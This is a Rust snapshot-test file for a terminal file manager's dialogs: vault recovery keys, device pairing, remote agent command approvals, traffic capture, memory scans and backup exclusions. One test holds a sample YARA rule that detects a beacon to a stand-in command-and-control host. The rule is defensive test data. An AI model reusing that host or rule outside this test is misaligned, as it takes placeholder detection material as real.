    let tax = vec![entry("2024", EntryKind::Dir, 4096, RECENT, false)];
    let created = Msg::VaultCreated { side: borg_core::Side::Left, cipher: VAULT.into(), key, opened: Ok(vault) };
    list_after(&mut stage, created, tax)?;
    Ok(stage)
}

fn ensure_whole_key(buffer: &Buffer) -> Result<()> {
    let shown: String = describe(buffer).split_whitespace().filter(|word| word.contains('-')).collect::<String>();
    let groups = RECOVERY_KEY.split('-').filter(|group| shown.contains(group)).count();
    anyhow::ensure!(groups == RECOVERY_KEY.split('-').count(), "the whole key shows\n{}", describe(buffer));
    Ok(())
}

#[test]
fn a_new_vault_shows_its_recovery_key_over_its_files() -> Result<()> {
    let mut stage = recovery_key_shown(SIZE)?;
    for msg in chars("8e9f") {
        stage.send(msg);
    }
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Recovery key")?;
    ensure_text(&buffer, "type the key's last group below")?;
    ensure_whole_key(&buffer)?;
    ensure_text(&buffer, "Papers · vault")?;
    check("vault_recovery_key", &stage, buffer)?;
    stage.send(key(KeyCode::Enter));
    ensure_text(&stage.render(stage.started)?, "Recovery key")?;
    for msg in chars("0a1b") {
        stage.send(msg);
    }
    stage.send(key(KeyCode::Enter));
    let buffer = stage.render(stage.started)?;
    ensure_no_text(&buffer, "Recovery key")?;
    Ok(())
}

#[test]
fn a_recovery_key_fits_a_narrow_screen() -> Result<()> {
    let mut stage = recovery_key_shown(GridSize { cols: 40, rows: 24 })?;
    let buffer = stage.render(stage.started)?;
    ensure_whole_key(&buffer)?;
    anyhow::ensure!(!describe(&buffer).contains("-…"), "no group is cut");
    check("vault_recovery_key_narrow", &stage, buffer)
}

#[test]
fn a_recovery_key_keeps_its_rows_on_a_short_screen() -> Result<()> {
    let mut stage = recovery_key_shown(GridSize { cols: 90, rows: 10 })?;
    let buffer = stage.render(stage.started)?;
    ensure_whole_key(&buffer)?;
    ensure_text(&buffer, RECOVERY_KEY_LAST)?;
    check("vault_recovery_key_short", &stage, buffer)
}

#[test]
fn a_vault_without_gocryptfs_offers_to_install_it() -> Result<()> {
    use borg_core::{Elevation, Installer, PackageManager, VaultError};
    let mut stage = stage(SIZE, Motion::STILL)?;
    let installer = Installer { manager: PackageManager::Apt, elevation: Some(Elevation::Sudo) };
    let error = VaultError::NoTool(Some(installer));
    stage.send(Msg::VaultFailed { side: borg_core::Side::Left, cipher: VAULT.into(), error });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "sudo apt-get install gocryptfs")?;
    check("vault_install_gocryptfs", &stage, buffer)
}

#[test]
fn a_pairing_approval_shows_over_the_remote_access_dialog() -> Result<()> {
    use borg_core::AgentEvent;
    let mut stage = stage(GridSize { cols: 90, rows: 34 }, Motion::STILL)?;
    stage.state.agent.connect = borg_core::ConnectInfo {
        name: "borg-web1".into(),
        program: "/home/deploy/.local/bin/borg".into(),
        ssh: Some("deploy@203.0.113.9".into()),
        relay: "wss://relay.example.com".into(),
    };
    stage.send(key(KeyCode::F(1))).send(key(KeyCode::Char('c')));
    let link = format!("borg://relay.example.com/{}#{}", "ab".repeat(32), "cd".repeat(16));
    stage.send(Msg::Agent(AgentEvent::Pairing(Ok(link))));
    let code = borg_link::PairingCode::of(&[0x04, 0x20, 0xc4, 0x14, 0x61, 0x8b, 0, 0]);
    let ask = borg_core::pair_ask("me@laptop", &code.rows(true), false);
    stage.send(Msg::Agent(AgentEvent::Ask { id: 1, ask }));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Pair this computer with borg?")?;
    ensure_text(&buffer, "Tab picks · Enter copies")?;
    check("pairing_over_remote_access", &stage, buffer)
}

#[test]
fn a_narrow_pairing_dialog_keeps_its_words_and_code_whole() -> Result<()> {
    use borg_core::AgentEvent;
    let mut stage = stage(GridSize { cols: 46, rows: 22 }, Motion::STILL)?;
    let code = borg_link::PairingCode::of(&[0x04, 0x20, 0xc4, 0x14, 0x61, 0x8b, 0, 0]);
    let ask = borg_core::pair_ask("me@laptop", &code.rows(true), false);
    stage.send(Msg::Agent(AgentEvent::Ask { id: 1, ask }));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "code on that computer.")?;
    check("pairing_code_narrow", &stage, buffer)
}

#[test]
fn a_narrow_approve_all_dialog_breaks_between_words() -> Result<()> {
    use borg_core::AgentEvent;
    let mut stage = stage(GridSize { cols: 46, rows: 20 }, Motion::STILL)?;
    let ask = borg_core::approve_all_ask("dev@harbor [873dd93b…]", "Default");
    stage.send(Msg::Agent(AgentEvent::Ask { id: 1, ask }));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "individual")?;
    check("approve_all_narrow", &stage, buffer)
}

/// What the borg on `web1` says waits in its Default session: a command an agent on another
/// computer asks to run.
fn host_feed(view_only: Option<&str>, approve_all: &[&str]) -> borg_core::AskFeed {
    use borg_core::{Ask, AskKind, DiffLine, Waiting};
    let command = "systemctl reload nginx";
    let ask = Ask {
        kind: AskKind::Run,
        summary: command.into(),
        place: "~/srv/menu".into(),
        origin: Some("dev@harbor [873dd93b…]".into()),
        body: vec![DiffLine::code(command)],
    };
    borg_core::AskFeed {
        run: "a1".into(),
        version: 1,
        waiting: if approve_all.is_empty() { vec![Waiting { id: 3, ask }] } else { Vec::new() },
        ended: Vec::new(),
        approve_all: approve_all.iter().map(|origin| (*origin).to_owned()).collect(),
        view_only: view_only.map(str::to_owned),
    }
}

fn host_asks(feed: borg_core::AskFeed) -> Msg {
    Msg::HostAsks { machine: "web1".into(), session: "default".into(), event: borg_core::HostEvent::Feed(feed) }
}

#[test]
fn a_request_waiting_on_a_watched_host_shows_over_the_local_panels() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.send(host_asks(host_feed(None, &[])));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Remote on web1")?;
    ensure_text(&buffer, "systemctl reload nginx")?;
    check("agent_host_run_approval", &stage, buffer)
}

#[test]
fn a_request_on_a_host_another_computer_controls_shows_without_answers() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.send(host_asks(host_feed(Some("ops@desk [5f0e11aa…]"), &[])));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "View only: ops@desk controls this session")?;
    check("agent_host_view_only", &stage, buffer)
}

#[test]
fn approve_all_on_a_watched_host_shows_a_badge_that_stops_it() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.send(host_asks(host_feed(None, &["dev@harbor [873dd93b…]"])));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Approve all on web1")?;
    check("agent_host_approve_all_badge", &stage, buffer)
}

#[test]
fn a_capture_asks_with_its_traffic_interface_and_length() -> Result<()> {
    use borg_core::{AgentEvent, CaptureRequest, CaptureScope, Transport};
    let mut stage = stage(SIZE, Motion::STILL)?;
    let request = CaptureRequest {
        interface: "en0".into(),
        seconds: Some(10),
        keep: Keep::Whole,
        filter: "udp port 53".into(),
        folder: "/home/dev/work".into(),
        administrator: false,
        processes: false,
        tls_keys: borg_core::TlsKeys::Off,
        keep_free_mib: None,
    };
    let scope = CaptureScope::Port { transport: Transport::Udp, port: 53 };
    let ask = borg_core::capture_ask(scope, None, &request, None);
    stage.send(Msg::Agent(AgentEvent::Ask { id: 1, ask }));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Remote wants to capture traffic")?;
    check("agent_capture_approval", &stage, buffer)
}

#[test]
fn a_file_another_computer_asks_to_create_names_that_computer_after_the_path() -> Result<()> {
    use borg_core::{AgentEvent, Ask, AskKind, Change, DiffLine};
    let mut stage = stage(SIZE, Motion::STILL)?;
    let site = "server {\n    listen 80;\n    server_name menu.example.com;\n    root /srv/menu;\n}";
    let body =
        (1..).zip(site.lines()).map(|(number, line)| DiffLine::diff(Change::Added, Some(number), line)).collect();
    let ask = Ask {
        kind: AskKind::Create,
        summary: "/etc/nginx/sites-available/menu".into(),
        place: String::new(),
        origin: Some("dev@harbor [873dd93b…]".into()),
        body,
    };
    stage.send(Msg::Agent(AgentEvent::Ask { id: 1, ask }));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "/etc/nginx/sites-available/menu · asked from dev@harbor [873dd93b…]")?;
    check("agent_remote_create_approval", &stage, buffer)
}

#[test]
fn an_upload_names_the_file_it_sends_from_the_other_computer() -> Result<()> {
    use borg_core::AgentEvent;
    let mut stage = stage(SIZE, Motion::STILL)?;
    let ask = borg_core::upload_ask(
        "/srv/menu/prices.csv".into(),
        Some("~/work/menu/prices.csv"),
        format!("{} (4200 bytes)", borg_ui::size_text(4200)),
        Some("dev@harbor [873dd93b…]".into()),
    );
    stage.send(Msg::Agent(AgentEvent::Ask { id: 1, ask }));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Source: ~/work/menu/prices.csv")?;
    check("agent_upload_approval", &stage, buffer)
}

#[test]
fn a_scan_asks_with_the_process_the_checks_and_the_agents_own_rules() -> Result<()> {
    use borg_core::{AgentEvent, ScanChecks, ScanSubject};
    let mut stage = stage(SIZE, Motion::STILL)?;
    let program = std::path::Path::new("/usr/bin/sample");
    let subject = ScanSubject { name: "sample", pid: 4100, program: Some(program) };
    let rules = "rule beacon {\n  strings: $host = \"c2.example.org\"\n  condition: $host\n}";
    let ask = borg_core::scan_ask(subject, ScanChecks::Both, Some(rules), Some("laptop".into()));
    stage.send(Msg::Agent(AgentEvent::Ask { id: 1, ask }));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Remote wants to scan process memory")?;
    check("agent_scan_approval", &stage, buffer)
}

#[test]
fn remote_console_names_the_host_and_session_and_mounts_the_right_panel() -> Result<()> {
    use borg_core::Side;
    let mut stage = stage(GridSize { cols: 110, rows: 24 }, Motion::STILL)?;
    stage.state.active = Side::Right;
    stage.send(Msg::MountRemote {
        side: Side::Right,
        machine: "prod".into(),
        session: "session-id".into(),
        name: "Deploy".into(),
    });
    let generation = stage.state.panel(Side::Right).generation();
    stage.send(Msg::Batch {
        side: Side::Right,
        generation,
        entries: vec![entry("etc", EntryKind::Dir, 4096, RECENT, false)],
    });
    stage.send(Msg::Listed { side: Side::Right, generation, error: None });
    stage.emulator.feed(b"\x1b[2J\x1b[Hremote:/# ");
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Host prod:Deploy")?;
    check("remote_console_panels", &stage, buffer)?;
    stage.send(ctrl('o'));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Host prod:Deploy console")?;
    check("remote_console", &stage, buffer)
}

#[test]
fn a_remote_panel_on_a_pre_quantum_host_says_so_in_its_title() -> Result<()> {
    use borg_core::{KeyExchange, RemoteChoice, RemoteHostInfo, Side};
    let mut stage = stage(GridSize { cols: 110, rows: 24 }, Motion::STILL)?;
    let choice = RemoteChoice {
        identity: "prod-key".into(),
        machine: "prod".into(),
        session: Some("session-id".into()),
        name: "Deploy".into(),
        info: RemoteHostInfo { exchange: Some(KeyExchange::PreQuantum), ..Default::default() },
        ..Default::default()
    };
    stage.send(Msg::RemoteCatalog { choices: vec![choice], complete: true });
    stage.send(Msg::MountRemote {
        side: Side::Right,
        machine: "prod".into(),
        session: "session-id".into(),
        name: "Deploy".into(),
    });
    let generation = stage.state.panel(Side::Right).generation();
    stage.send(Msg::Batch {
        side: Side::Right,
        generation,
        entries: vec![entry("etc", EntryKind::Dir, 4096, RECENT, false)],
    });
    stage.send(Msg::Listed { side: Side::Right, generation, error: None });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Host prod:Deploy")?;
    ensure_text(&buffer, " Pre-quantum ")?;
    check("remote_panel_pre_quantum", &stage, buffer)
}

#[test]
fn remote_console_failure_remains_visible_when_typing() -> Result<()> {
    use borg_core::Side;
    let mut stage = stage(GridSize { cols: 110, rows: 24 }, Motion::STILL)?;
    stage.send(Msg::MountRemote {
        side: Side::Left,
        machine: "prod".into(),
        session: "id".into(),
        name: "Deploy".into(),
    });
    let error = "Host prod does not support remote consoles. Update and restart its Borg binary.";
    stage.send(Msg::RemoteConsoleClosed { machine: "prod".into(), session: "id".into(), error: error.into() });
    stage.send(key(KeyCode::Char('a')));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, error)?;
    check("remote_console_failure", &stage, buffer)
}

#[test]
fn raw_remote_app_owns_the_screen_without_using_an_alternate_buffer() -> Result<()> {
    use borg_core::{ShellView, Side};
    let mut stage = stage(GridSize { cols: 110, rows: 24 }, Motion::STILL)?;
    stage.send(Msg::MountRemote {
        side: Side::Left,
        machine: "prod".into(),
        session: "id".into(),
        name: "Deploy".into(),
    });
    stage.emulator.feed(
        b"\x1b[2J\x1b[Htop - remote host\r\nPID  USER      COMMAND\r\n123  admin     worker\r\n456  admin     top",
    );
    stage.send(Msg::Observe(ShellView {
        foreground: borg_term::Foreground::Program,
        raw_input: true,
        ..Default::default()
    }));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "top - remote host")?;
    ensure_text(&buffer, "Host prod:Deploy console")?;
    ensure_text(&buffer, "program running")?;
    check("remote_raw_app", &stage, buffer)
}

#[test]
fn remote_labels_are_visible_in_picker_rename_prompt_panels_and_console() -> Result<()> {
    use borg_core::{RemoteChoice, RemoteHostInfo, RemoteNames, Side};
    let mut stage = stage(GridSize { cols: 130, rows: 28 }, Motion::STILL)?;
    let choices = vec![RemoteChoice {
        identity: "paired-key".into(),
        machine: "demo-host".into(),
        session: Some("default".into()),
        name: "Default".into(),
        info: RemoteHostInfo {
            version: Some("0.8.0".into()),
            platform: Some("linux / x86_64".into()),
            service: Some(true),
            latency_ms: Some(172),
            relay: "wss://relay.example".into(),
            exchange: None,
        },
        ..Default::default()
    }];
    let mut names = RemoteNames::default();
    names.set("paired-key", None, "Docker Lab").unwrap();
    names.set("paired-key", Some("default"), "Deploy").unwrap();
    stage.send(Msg::RemoteNames(Ok(names)));
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('h'), KeyModifiers::ALT)));
    stage.send(Msg::RemoteCatalog { choices, complete: true });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Host Docker Lab · Deploy · v0.8.0")?;
    ensure_text(&buffer, "Original host: demo-host · Session: Default")?;
    ensure_text(&buffer, "F2: rename host")?;
    check("remote_labels_picker", &stage, buffer)?;
    stage.send(key(KeyCode::F(2)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Rename host label")?;
    ensure_text(&buffer, "Docker Lab")?;
    check("remote_labels_prompt", &stage, buffer)?;
    stage.send(key(KeyCode::Esc)).send(key(KeyCode::Esc));
    stage.send(Msg::MountRemote {
        side: Side::Left,
        machine: "demo-host".into(),
        session: "default".into(),
        name: "Default".into(),
    });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Host Docker Lab:Deploy")?;
    check("remote_labels_panels", &stage, buffer)?;
    stage.send(ctrl('o'));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Host Docker Lab:Deploy console")?;
    check("remote_labels_console", &stage, buffer)
}

#[test]
fn remote_panel_copy_identifies_the_destination_and_shows_transfer_progress() -> Result<()> {
    use borg_core::{Action, Pointer, Side};
    let mut stage = stage(GridSize { cols: 132, rows: 28 }, Motion::STILL)?;
    stage.send(key(KeyCode::Down));
    stage.send(Msg::MountRemote {
        side: Side::Right,
        machine: "deploy".into(),
        session: "work".into(),
        name: "Work".into(),
    });
    stage.send(Msg::Pointer(Pointer::Action(Action::Copy)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "host deploy:Work")?;
    check("remote_copy_prompt", &stage, buffer)?;
    stage.send(key(KeyCode::Enter));
    let id = stage.state.jobs.last().unwrap().id;
    stage.send(Msg::Job {
        id,
        event: borg_jobs::Event::Progress(borg_jobs::Progress {
            done: borg_jobs::Totals { files: 1, bytes: 262144 },
            total: borg_jobs::Totals { files: 3, bytes: 1048576 },
            current: PathBuf::from("/tmp/deploy/archive.bin"),
        }),
    });
    let buffer = stage.render(stage.started)?;
    check("remote_copy_progress", &stage, buffer)
}

#[test]
fn regular_mirror_host_shows_remote_control_and_local_reclamation() -> Result<()> {
    let mut stage = stage(GridSize { cols: 132, rows: 28 }, Motion::STILL)?;
    stage.state.notice = Some(borg_i18n::tr!(mirror_remote_control).replace("{computer}", "Laptop"));
    let buffer = stage.render(stage.started)?;
    check("regular_mirror_remote_control", &stage, buffer)?;
    stage.state.notice = Some(borg_i18n::tr!(mirror_local_control).into());
    let buffer = stage.render(stage.started)?;
    check("regular_mirror_local_control", &stage, buffer)
}

#[test]
fn translated_panels_language_picker_and_confirmation() -> Result<()> {
    for locale in borg_i18n::Locale::ALL.into_iter().skip(1) {
        let mut stage = stage(GridSize { cols: 110, rows: 28 }, Motion::STILL)?;
        stage.state.settings.preferences.language = locale;
        let buffer = stage.render(stage.started)?;
        check(&format!("locale_{}_panels", locale.code()), &stage, buffer)?;
        stage.send(Msg::Pointer(borg_core::Pointer::Action(borg_core::Action::PickLanguage)));
        let buffer = stage.render(stage.started)?;
        ensure_text(&buffer, locale.name())?;
        check(&format!("locale_{}_language_picker", locale.code()), &stage, buffer)?;
        stage.send(key(KeyCode::Esc));
        stage.send(key(KeyCode::F(10)));
        let buffer = stage.render(stage.started)?;
        check(&format!("locale_{}_quit", locale.code()), &stage, buffer)?;
    }
    Ok(())
}

#[test]
fn unavailable_hosts_can_be_forgotten_with_a_local_confirmation() -> Result<()> {
    let mut stage = staged(Motion::STILL, QUIET, project(), CLOCK)?;
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('h'), KeyModifiers::ALT)));
    stage.send(Msg::RemoteCatalog {
        choices: vec![borg_core::RemoteChoice {
            machine: "offline-lab".into(),
            name: "Unavailable: connection timed out".into(),
            ..Default::default()
        }],
        complete: true,
    });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "F8: forget this unavailable host")?;
    check("remote_unavailable_host", &stage, buffer)?;
    stage.send(key(KeyCode::Char('m')));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "No session is available on offline-lab")?;
    ensure_text(&buffer, "R: refresh  F8: forget host")?;
    check("remote_unavailable_host_mirror", &stage, buffer)?;
    stage.send(key(KeyCode::F(8)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Forget paired host")?;
    ensure_text(&buffer, "files are kept")?;
    check("remote_host_forget_confirm", &stage, buffer)?;
    stage.send(key(KeyCode::Char('y')));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Forgetting the paired host")?;
    check("remote_host_forgetting", &stage, buffer)
}

/// Sends a message and returns the Time Machine requests it led to.
fn backup_requests(stage: &mut Stage, msg: Msg) -> Vec<borg_core::BackupRequest> {
    borg_core::update(&mut stage.state, msg, stage.started)
        .into_iter()
        .filter_map(|effect| match effect {
            borg_core::Effect::Backup(request) => Some(request),
            _ => None,
        })
        .collect()
}

fn backup_item(path: &str, dir: bool, size: Option<u64>, exclusion: borg_core::Exclusion) -> borg_core::BackupItem {
    borg_core::BackupItem { path: path.into(), dir, size, exclusion, ..borg_core::BackupItem::default() }
}

fn backup_found(stage: &mut Stage, request: &borg_core::BackupRequest, items: Vec<borg_core::BackupItem>) {
    use borg_core::{BackupEvent, BackupRequest};
    let (BackupRequest::Inspect { id, .. } | BackupRequest::Caches { id, .. } | BackupRequest::All { id, .. }) =
        *request
    else {
        panic!("not a search: {request:?}");
    };
    let sizes: Vec<_> = items.iter().filter_map(|item| Some((item.path.clone(), item.size?))).collect();
    stage.send(Msg::Backup(BackupEvent::Found { id, items }));
    for (path, bytes) in sizes {
        stage.send(Msg::Backup(BackupEvent::Sized { id, path, bytes }));
    }
    stage.send(Msg::Backup(BackupEvent::Progress { id, folders: 214 }));
    stage.send(Msg::Backup(BackupEvent::Finished { id, error: None }));
}

#[test]
fn time_machine_marks_excluded_entries_and_lists_exclusions_by_kind() -> Result<()> {
    use borg_core::{BackupEvent, BackupListing, BackupRequest, Exclusion};
    let mut stage = staged(Motion::STILL, Preferences { nerd_font: true, ..QUIET }, project(), CLOCK)?;
    stage.state.backup.available = true;
    let listings = backup_requests(&mut stage, key(KeyCode::Home));
    let Some(BackupRequest::Listing { side, generation, dir }) = listings.into_iter().next() else {
        anyhow::bail!("the panels ask which entries are excluded");
    };
    let listing = BackupListing { folder: Exclusion::Included, entries: vec![("target".into(), Exclusion::Sticky)] };
    stage.send(Msg::Backup(BackupEvent::Listing { side, generation, dir, result: Ok(listing) }));
    hover(&mut stage, "target");
    stage.send(ctrl('l'));
    let facts = borg_core::Facts {
        nature: borg_core::Nature::Folder,
        size: 4096,
        permissions: 0o755,
        owner: "me".into(),
        group: "staff".into(),
        modified: at(RECENT),
        accessed: at(RECENT),
        created: at(OLD),
        inode: 1_234_568,
        links: 4,
        items: Some(3),
        disk: None,
        backup: Some(Exclusion::Sticky),
        drive: None,
    };
    peek(&mut stage, borg_core::Aside::Info, borg_core::Peek::Info(facts))?;
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "⊘")?;
    ensure_text(&buffer, "1 item not backed up")?;
    ensure_text(&buffer, "Excluded · follows the item")?;
    check("time_machine_panel_marks", &stage, buffer)?;
    stage.send(ctrl('l'));

    let root = "/home/me/projects/borg";
    hover(&mut stage, "src");
    stage.send(key(KeyCode::Insert));
    hover(&mut stage, "target");
    stage.send(key(KeyCode::Insert));
    let opened = backup_requests(&mut stage, Msg::Key(KeyEvent::new(KeyCode::Char('t'), KeyModifiers::ALT)));
    let [inspect @ BackupRequest::Inspect { .. }] = &opened[..] else {
        anyhow::bail!("Alt-T inspects the selection: {opened:?}")
    };
    backup_found(
        &mut stage,
        inspect,
        vec![
            backup_item(&format!("{root}/src"), true, None, Exclusion::Included),
            backup_item(&format!("{root}/target"), true, None, Exclusion::Sticky),
        ],
    );
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "2 items in ~/projects/borg")?;
    check("time_machine_selection", &stage, buffer)?;

    let caches = backup_requests(&mut stage, key(KeyCode::Char('2')));
    let [caches @ BackupRequest::Caches { .. }] = &caches[..] else { anyhow::bail!("Caches looks for build folders") };
    backup_found(
        &mut stage,
        caches,
        vec![
            backup_item(&format!("{root}/target"), true, Some(7_516_192_768), Exclusion::Sticky),
            backup_item(&format!("{root}/website/node_modules"), true, Some(431_013_478), Exclusion::Included),
            backup_item(&format!("{root}/website/dist"), true, Some(12_582_912), Exclusion::Included),
            backup_item(&format!("{root}/scripts/__pycache__"), true, Some(86_016), Exclusion::Included),
            backup_item(
                &format!("{root}/target/doc"),
                true,
                Some(52_428_800),
                Exclusion::Inside(format!("{root}/target").into()),
            ),
        ],
    );
    stage.send(key(KeyCode::Down)).send(key(KeyCode::Char(' '))).send(key(KeyCode::Char(' ')));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "423M still backed up")?;
    check("time_machine_caches", &stage, buffer)?;

    let all = backup_requests(&mut stage, key(KeyCode::Char('3')));
    let [all @ BackupRequest::All { .. }] = &all[..] else { anyhow::bail!("All exclusions searches everywhere") };
    let missing =
        borg_core::BackupItem { missing: true, ..backup_item("/home/me/.cache/pip", true, None, Exclusion::Path) };
    backup_found(
        &mut stage,
        all,
        vec![
            backup_item(&format!("{root}/target"), true, None, Exclusion::Sticky),
            backup_item("/home/me/.npm", true, None, Exclusion::Path),
            missing,
            borg_core::BackupItem { volume: true, ..backup_item("/Volumes/Spare", true, None, Exclusion::Volume) },
            backup_item("/System", true, None, Exclusion::System),
            backup_item("/home/me/Library/Caches", true, None, Exclusion::System),
        ],
    );
    stage.send(key(KeyCode::Down)).send(key(KeyCode::Char('i')));
    anyhow::ensure!(
        stage.state.backup.window.working.is_some_and(|(_, password)| password),
        "a fixed path needs the password"
    );
    let buffer = stage.render(stage.started + Duration::from_secs(1))?;
    ensure_text(&buffer, "Fixed path · changing one asks for your password")?;
    ensure_text(&buffer, "Waiting for your password")?;
    let shot = Snapshot::from_buffer(buffer.clone(), &stage.palette, None);
    let at = |text: &str| {
        let (column, row) = shot.find(text).unwrap_or_else(|| panic!("{text} on screen\n{}", shot.lines().join("\n")));
        let down = crossterm::event::MouseEventKind::Down(crossterm::event::MouseButton::Left);
        let click = crossterm::event::MouseEvent { kind: down, column, row, modifiers: KeyModifiers::NONE };
        borg_ui::mouse_input(&stage.state, click, false, stage.started)
    };
    assert!(
        matches!(at("/System"), Some(Msg::Pointer(borg_core::Pointer::DialogRow(4)))),
        "a click finds the item under the headings above it"
    );
    check("time_machine_all", &stage, buffer)?;

    stage.send(key(KeyCode::Char('a'))).send(key(KeyCode::Tab)).send(key(KeyCode::Char(' ')));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "[x] Fixed path")?;
    check("time_machine_add", &stage, buffer)
}

#[test]
fn time_machine_list_scrolls_only_when_the_cursor_leaves_it() -> Result<()> {
    use borg_core::{BackupRequest, Exclusion};
    let mut stage = staged(Motion::STILL, Preferences { nerd_font: true, ..QUIET }, project(), CLOCK)?;
    stage.state.backup.available = true;
    let opened = backup_requests(&mut stage, Msg::Key(KeyEvent::new(KeyCode::Char('t'), KeyModifiers::ALT)));
    let caches = opened.iter().find(|request| matches!(request, BackupRequest::Caches { .. }));
    let caches = caches.context("with nothing marked, Alt-T opens on Caches here")?.clone();
    let found = (0..40)
        .map(|n| {
            backup_item(&format!("/home/me/projects/borg/app{n:02}/node_modules"), true, None, Exclusion::Included)
        })
        .collect();
    backup_found(&mut stage, &caches, found);
    let row_of = |buffer: &Buffer, name: &str| {
        (0..buffer.area.height).find(|&y| {
            let line: String = (0..buffer.area.width).map(|x| buffer[(x, y)].symbol()).collect();
            line.contains(name)
        })
    };
    for _ in 0..20 {
        stage.send(key(KeyCode::Down));
    }
    let bottom = row_of(&stage.render(stage.started)?, "app20/").context("the cursor's row is shown")?;
    stage.send(key(KeyCode::Up)).send(key(KeyCode::Up));
    let buffer = stage.render(stage.started)?;
    anyhow::ensure!(
        row_of(&buffer, "app18/") == Some(bottom - 2),
        "moving up inside the list moves the cursor, not the list"
    );
    anyhow::ensure!(row_of(&buffer, "app20/") == Some(bottom), "the rows below the cursor stay where they were");
    Ok(())
}

#[test]
fn time_machine_window_takes_clicks_on_its_tabs_rows_and_keys() -> Result<()> {
    use borg_core::{BackupRequest, Exclusion, Pointer};
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = staged(Motion::STILL, Preferences { nerd_font: true, ..QUIET }, project(), CLOCK)?;
    stage.state.backup.available = true;
    let opened = backup_requests(&mut stage, Msg::Key(KeyEvent::new(KeyCode::Char('t'), KeyModifiers::ALT)));
    let caches = opened.iter().find(|request| matches!(request, BackupRequest::Caches { .. }));
    let caches = caches.context("with nothing marked, Alt-T opens on Caches here")?.clone();
    let found = (0..40)
        .map(|n| {
            backup_item(&format!("/home/me/projects/borg/app{n:02}/node_modules"), true, None, Exclusion::Included)
        })
        .collect();
    backup_found(&mut stage, &caches, found);
    for _ in 0..25 {
        stage.send(key(KeyCode::Down));
    }
    let event = |kind, (column, row)| MouseEvent { kind, column, row, modifiers: KeyModifiers::NONE };
    let left = MouseEventKind::Down(MouseButton::Left);
    let find = |stage: &mut Stage, text: &str| -> Result<(u16, u16)> {
        let screen = Snapshot::from_buffer(stage.render(stage.started)?, &stage.palette, None);
        screen.find(text).with_context(|| format!("{text} on screen\n{}", screen.lines().join("\n")))
    };
    let hit = |stage: &Stage, kind, at| borg_ui::mouse_input(&stage.state, event(kind, at), false, stage.started);
    let pressed = |msg: Option<Msg>, code| matches!(msg, Some(Msg::Key(KeyEvent { code: c, .. })) if c == code);
    let tap = |stage: &mut Stage, kind, text: &str| -> Result<Option<Msg>> {
        let at = find(stage, text)?;
        Ok(hit(stage, kind, at))
    };

    let row = tap(&mut stage, left, "app22/")?;
    assert!(
        matches!(row, Some(Msg::Pointer(Pointer::DialogRow(22)))),
        "a click finds rows in a scrolled list: {row:?}"
    );
    stage.send(row.unwrap());
    assert_eq!(stage.state.backup.window.list().cursor, 22);
    assert!(pressed(tap(&mut stage, left, "app22/")?, KeyCode::Enter), "a second click shows it");
    let mark = tap(&mut stage, MouseEventKind::Down(MouseButton::Right), "app23/")?;
    assert!(matches!(mark, Some(Msg::Pointer(Pointer::DialogMark(23)))), "{mark:?}");
    stage.send(mark.unwrap());
    let list = stage.state.backup.window.list();
    assert_eq!((list.cursor, list.marks.len()), (23, 1), "a right-click marks the row, as in the panels");
    let wheel = tap(&mut stage, MouseEventKind::ScrollDown, "app23/")?;
    stage.send(wheel.unwrap());
    assert_eq!(stage.state.backup.window.list().cursor, 24, "the wheel moves through the list");

    assert!(pressed(tap(&mut stage, left, "E Exclude")?, KeyCode::Char('e')));
    assert!(pressed(tap(&mut stage, left, "3 All exclusions")?, KeyCode::Char('3')));
    let beside = hit(&stage, left, (0, 1)).unwrap();
    let effects = borg_core::update(&mut stage.state, beside, stage.started);
    assert!(stage.state.overlay.is_none(), "a click beside the window closes it");
    assert!(effects.iter().any(|effect| matches!(effect, borg_core::Effect::Backup(BackupRequest::Cancel))));
    Ok(())
}

fn folders() -> borg_core::Folders {
    borg_core::Folders::new(
        vec!["/home/me/projects/site".into(), "/srv/www".into()],
        vec!["/home/me/Downloads".into(), "/var/log".into(), "/home/me/projects/borg".into()],
        Some(HOME.into()),
    )
}

#[test]
fn typing_cd_lists_the_hotlist_and_recent_folders_above_the_command_line() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.state.folders = folders();
    stage.shell(b"cd ");
    stage.send(key(KeyCode::Up));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Tab Complete · Enter Open")?;
    ensure_text(&buffer, "★ ~/projects/site")?;
    check("cd_picker", &stage, buffer)
}

